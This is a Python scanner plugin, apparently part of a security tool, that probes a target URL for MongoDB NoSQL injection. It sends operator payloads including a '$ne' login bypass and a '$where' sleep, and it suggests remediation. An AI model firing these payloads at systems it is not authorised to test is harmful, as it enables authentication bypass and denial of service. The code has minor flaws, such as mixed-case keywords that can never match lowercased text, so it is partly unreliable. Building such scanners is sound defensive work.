"""NoSQL 注入检测 POC（MongoDB 等）"""

import asyncio
import json
import urllib.parse
from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_HIGH, SEVERITY_MEDIUM


class NoSQLInjectionPOC(BasePOC):
    tags = ["injection", "nosql", "sqli"]
    name = "NoSQL 注入"
    severity = SEVERITY_HIGH
    category = "注入攻击"

    # 测试参数名（常见于 MongoDB 应用）
    TEST_PARAMS = [
        "id", "user", "username", "email", "password",
        "query", "search", "keyword", "key", "q",
        "filter", "uid", "pid", "cid", "aid",
        "name", "title", "content", "data",
        "category", "type", "status", "role",
    ]

    # NoSQL 注入测试 payload（MongoDB 语法）
    PAYLOADS = [
        # 恒真
        '{"$ne": null}', '{"$ne": ""}', '{"$gt": ""}', '{"$gt": 0}',
        # 恒假
        '{"$eq": ""}', '{"$ne": "xxxxxxxxxx"}',
        # 数组注入
        '{"$in": ["admin", "root"]}',
        '{"$nin": [""]}',
        # 逻辑操作符
        '{"$or": [{"admin": "true"}]}',
        '{"$and": [{}, {"a": "b"}]}',
        # 注释/拼接
        '{"$where": "sleep(5000)"}',
        # 经典
        '{"username": {"$ne": null}, "password": {"$ne": null}}',
    ]

    # 报错/延迟特征
    ERROR_KEYWORDS = [
        "mongodb", "mongo", "nosql", "bson",
        "cannot", "syntax error", "invalid", "$where",
        "ReferenceError", "TypeError", "exception",
        "stack trace", "MongoError", "CastError",
    ]

    async def check(self):
        # 先探测一个参数，看响应是否正常
        test_url = self.target.url
        parsed = urllib.parse.urlparse(test_url)
        params = urllib.parse.parse_qs(parsed.query)

        if not params:
            # 无参数，尝试对常见路径发送 POST（JSON body）
            return await self._check_post_json()

        for param_name in self.get_params(self.TEST_PARAMS):
            if param_name not in params:
                continue
            original_values = params[param_name]
            if not original_values:
                continue
            original_value = original_values[0]

            # 遍历 payloads
            for payload in self.PAYLOADS[:6]:  # 限制数量，避免过多请求
                # 构造注入 URL（GET）
                injected_params = params.copy()
                injected_params[param_name] = [f"{original_value}{payload}"]
                query_str = urllib.parse.urlencode(injected_params, doseq=True)
                injected_url = urllib.parse.urlunparse(
                    (parsed.scheme, parsed.netloc, parsed.path,
                     parsed.params, query_str, "")
                )

                resp = await self.http.get(injected_url)
                if not resp:
                    continue

                text = resp.get("text", "")
                status = resp.get("status", 0)

                # 检查报错特征
                text_lower = text.lower()
                for kw in self.ERROR_KEYWORDS:
                    if kw in text_lower:
                        self.logger.add_result(ScanResult(
                            module="漏洞扫描",
                            name=self.name,
                            severity=SEVERITY_HIGH,
                            target=injected_url,
                            detail=f"NoSQL 注入报错特征，参数: {param_name}，payload: {payload[:60]}",
                            evidence=f"关键词: {kw}\n"
                                     f"响应状态: {status}\n"
                                     f"响应片段: {text[:200]}",
                            solution="1. 使用参数化查询（MongoDB 使用 $eq 等安全操作符）\n"
                                     "2. 对用户输入做类型校验，禁止直接拼接 NoSQL 操作符\n"
                                     "3. 配置 MongoDB 禁用 $where 操作符\n"
                                     "4. 使用 ORM/ODM 框架的安全 API"
                        ))
                        return True

                # 检查响应差异（简单盲注判断）
                # 对「恒真」和「恒假」payload，比较响应长度/内容
                # 此处简化：仅标记需要进一步验证
                await asyncio.sleep(0.1)

        return None

    async def _check_post_json(self):
        """尝试 POST JSON body 注入"""
        json_payloads = [
            {"query": {"$ne": None}},
            {"filter": {"$where": "sleep(5000)"}},
            {"user": {"$ne": ""}, "pass": {"$ne": ""}},
        ]
        for jp in json_payloads:
            resp = await self.http.post(
                self.target.url,
                headers={"Content-Type": "application/json"},
                data=json.dumps(jp)
            )
            if not resp:
                continue
            text = resp.get("text", "").lower()
            for kw in self.ERROR_KEYWORDS:
                if kw in text:
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=SEVERITY_HIGH,
                        target=self.target.url,
                        detail=f"NoSQL 注入（POST JSON），payload: {jp}",
                        evidence=f"关键词: {kw}\n响应片段: {resp.get('text', '')[:200]}",
                        solution="禁止在 MongoDB 查询中直接拼接用户输入；"
                                   "使用白名单校验输入字段名；禁用 $where"
                    ))
                    return True
        return None